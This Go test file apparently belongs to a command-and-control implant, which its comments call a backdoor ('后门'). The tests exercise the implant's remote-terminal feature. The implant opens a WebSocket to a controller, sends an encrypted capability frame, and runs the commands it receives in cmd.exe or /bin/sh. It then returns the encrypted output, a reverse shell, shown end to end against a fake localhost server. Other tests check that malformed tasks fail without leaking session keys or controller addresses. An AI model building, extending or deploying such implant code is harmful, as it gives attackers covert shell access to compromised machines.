package main

import (
	"bufio"
	"encoding/binary"
	"io"
	"net"
	"runtime"
	"strings"
	"testing"
	"time"

	"xuantong/tcpproto"
)

// TestExecuteTerminalRejectsBadContent 校 0xB3 内容非法时业务失败且不回显敏感段。
func TestExecuteTerminalRejectsBadContent(t *testing.T) {
	b, err := newBeacon(&config{ListenerAddr: "127.0.0.1:1", PSK: testPSKHex, SleepSeconds: 5})
	if err != nil {
		t.Fatal(err)
	}
	const key = "00112233445566778899aabbccddeeff"
	cases := map[string]string{
		"空内容":     "",
		"两段":      "ws://1.2.3.4/pty/x|" + key,
		"非 ws 地址": "http://1.2.3.4/pty/x|" + key + "|cmd.exe",
		"旧共享密钥":   "ws://1.2.3.4/pty/x|0123456789abcdef|cmd.exe",
		"空可执行路径":  "ws://1.2.3.4/pty/x|" + key + "|",
	}
	for name, content := range cases {
		t.Run(name, func(t *testing.T) {
			res := b.execute(tcpproto.Task{ID: "t", Type: "0xB3", Content: []byte(content), Token: 1})
			if res.Status != tcpproto.StatusError {
				t.Fatalf("非法内容应当失败：%+v", res)
			}
			out := string(res.Output)
			// 失败原因不得回显会话密钥或具体终端地址（错误文案里出现 "ws://" 这个
			// 协议名是允许的，泄露的是地址本身）。
			if strings.Contains(out, key) || strings.Contains(out, "1.2.3.4") {
				t.Fatalf("失败原因泄露了敏感段：%q", out)
			}
		})
	}
}

// TestTerminalSessionAgainstFakePTY 用最小 pty_worker 模拟器跑一遍终端面：
//
//	后门连 WS → 先发 v3 能力声明帧（XVB3CAP|3）→ 服务端下发加密输入 →
//	后门拉起 shell 执行 → 回传加密输出（Windows 还会回显输入）。
//
// 校验点：能力声明帧可被服务端用会话密钥解开、AAD 方向正确、shell 输出
// 能被服务端解出预期标记——这正是与平台 pty_worker 互通的全部关键点。
func TestTerminalSessionAgainstFakePTY(t *testing.T) {
	keyHex := "000102030405060708090a0b0c0d0e0f"
	key, err := tcpproto.TerminalFrameKey(keyHex)
	if err != nil {
		t.Fatal(err)
	}
	execPath := "cmd.exe"
	if runtime.GOOS != "windows" {
		execPath = "/bin/sh"
	}

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("监听失败：%v", err)
	}
	defer ln.Close()

	type frameRecord struct {
		direction string
		plain     string
	}
	frames := make(chan frameRecord, 32)
	srvErr := make(chan error, 1)
	go func() {
		conn, aerr := ln.Accept()
		if aerr != nil {
			srvErr <- aerr
			return
		}
		defer conn.Close()
		_ = conn.SetDeadline(time.Now().Add(20 * time.Second))
		br := bufio.NewReader(conn)
		reqLine, _ := br.ReadString('\n')
		keyB64 := ""
		for {
			line, rerr := br.ReadString('\n')
			if rerr != nil {
				srvErr <- rerr
				return
			}
			trimmed := strings.TrimSpace(line)
			if trimmed == "" {
				break
			}
			if name, value, ok := strings.Cut(trimmed, ":"); ok &&
				strings.EqualFold(strings.TrimSpace(name), "Sec-WebSocket-Key") {
				keyB64 = strings.TrimSpace(value)
			}
		}
		if !strings.Contains(reqLine, "101") && !strings.Contains(reqLine, "GET") {
			srvErr <- io.ErrUnexpectedEOF
			return
		}
		accept := wsAccept(keyB64)
		if _, werr := io.WriteString(conn, "HTTP/1.1 101 Switching Protocols\r\n"+
			"Upgrade: websocket\r\nConnection: Upgrade\r\n"+
			"Sec-WebSocket-Accept: "+accept+"\r\n\r\n"); werr != nil {
			srvErr <- werr
			return
		}
		// 1) 第一帧必须是能力声明帧。
		first, rerr := readTestTextFrame(br)
		if rerr != nil {
			srvErr <- rerr
			return
		}
		capPlain, ok := tcpproto.OpenTerminal(first, key, tcpproto.TerminalDirectionRequest)
		if !ok || capPlain != tcpproto.TerminalCapabilityPlain() {
			srvErr <- &protocolError{"能力声明帧不符: " + capPlain}
			return
		}
		// 2) 下发一条命令（rsp 方向加密）。
		cmdFrame, serr := tcpproto.SealTerminal("echo terminal-e2e\r\n", key,
			tcpproto.TerminalDirectionResponse)
		if serr != nil {
			srvErr <- serr
			return
		}
		if werr := writeTestTextFrame(conn, cmdFrame); werr != nil {
			srvErr <- werr
			return
		}
		// 3) 收后门的帧（回显 / 输出），直到看到预期标记。
		deadline := time.Now().Add(10 * time.Second)
		for time.Now().Before(deadline) {
			_ = conn.SetReadDeadline(deadline)
			msg, rerr := readTestTextFrame(br)
			if rerr != nil {
				srvErr <- rerr
				return
			}
			plain, ok := tcpproto.OpenTerminal(msg, key, tcpproto.TerminalDirectionRequest)
			if !ok {
				srvErr <- &protocolError{"后门回帧解密失败"}
				return
			}
			frames <- frameRecord{direction: tcpproto.TerminalDirectionRequest, plain: plain}
			if strings.Contains(plain, "terminal-e2e") {
				srvErr <- nil
				return
			}
		}
		srvErr <- &protocolError{"等待终端输出超时"}
	}()

	// 后门侧：直接建会话（跳过 0xB3 下发链路，聚焦终端面协议）。
	wsURL := "ws://" + ln.Addr().String() + "/pty/e2e"
	sess, serr := newTerminalSession(tcpproto.Terminal{WSAddr: wsURL, KeyHex: keyHex, Exec: execPath})
	if serr != nil {
		t.Fatalf("建立终端会话失败：%v", serr)
	}
	go sess.run()
	defer sess.close()

	select {
	case e := <-srvErr:
		if e != nil {
			t.Fatalf("终端面协议不符：%v", e)
		}
	case <-time.After(15 * time.Second):
		t.Fatal("等待终端面协议结束超时")
	}
}

// protocolError 是测试用的协议不符错误。
type protocolError struct{ msg string }

func (e *protocolError) Error() string { return e.msg }

// readTestTextFrame 读一条客户端文本帧（服务端视角：帧带掩码）。
func readTestTextFrame(br *bufio.Reader) (string, error) {
	var hdr [2]byte
	if _, err := io.ReadFull(br, hdr[:]); err != nil {
		return "", err
	}
	op := hdr[0] & 0x0f
	masked := hdr[1]&0x80 != 0
	length := int64(hdr[1] & 0x7f)
	switch length {
	case 126:
		var ext [2]byte
		if _, err := io.ReadFull(br, ext[:]); err != nil {
			return "", err
		}
		length = int64(binary.BigEndian.Uint16(ext[:]))
	case 127:
		var ext [8]byte
		if _, err := io.ReadFull(br, ext[:]); err != nil {
			return "", err
		}
		length = int64(binary.BigEndian.Uint64(ext[:]))
	}
	var mask [4]byte
	if masked {
		if _, err := io.ReadFull(br, mask[:]); err != nil {
			return "", err
		}
	}
	payload := make([]byte, length)
	if _, err := io.ReadFull(br, payload); err != nil {
		return "", err
	}
	if masked {
		for i := range payload {
			payload[i] ^= mask[i%4]
		}
	}
	switch op {
	case wsOpText, wsOpBinary:
		return string(payload), nil
	case wsOpPing, wsOpPong, wsOpClose:
		return "", io.EOF
	default:
		return "", io.ErrUnexpectedEOF
	}
}

// writeTestTextFrame 写一条服务端文本帧（不掩码）。
func writeTestTextFrame(w io.Writer, payload string) error {
	head := []byte{0x80 | wsOpText}
	n := len(payload)
	switch {
	case n < 126:
		head = append(head, byte(n))
	case n <= 0xffff:
		head = append(head, 126, byte(n>>8), byte(n))
	default:
		head = append(head, 127)
		var lb [8]byte
		binary.BigEndian.PutUint64(lb[:], uint64(n))
		head = append(head, lb[:]...)
	}
	_, err := w.Write(append(head, []byte(payload)...))
	return err
}

// TestTerminalWSHandshakeRejects 校终端地址协议非法时明确报错（不静默降级）。
func TestTerminalWSHandshakeRejects(t *testing.T) {
	for _, addr := range []string{"http://1.2.3.4/x", "wss://1.2.3.4/x", "ws://", ":::"} {
		if _, err := dialTerminalWS(addr, "00112233445566778899aabbccddeeff"); err == nil {
			t.Fatalf("非法终端地址应当报错：%q", addr)
		}
	}
}
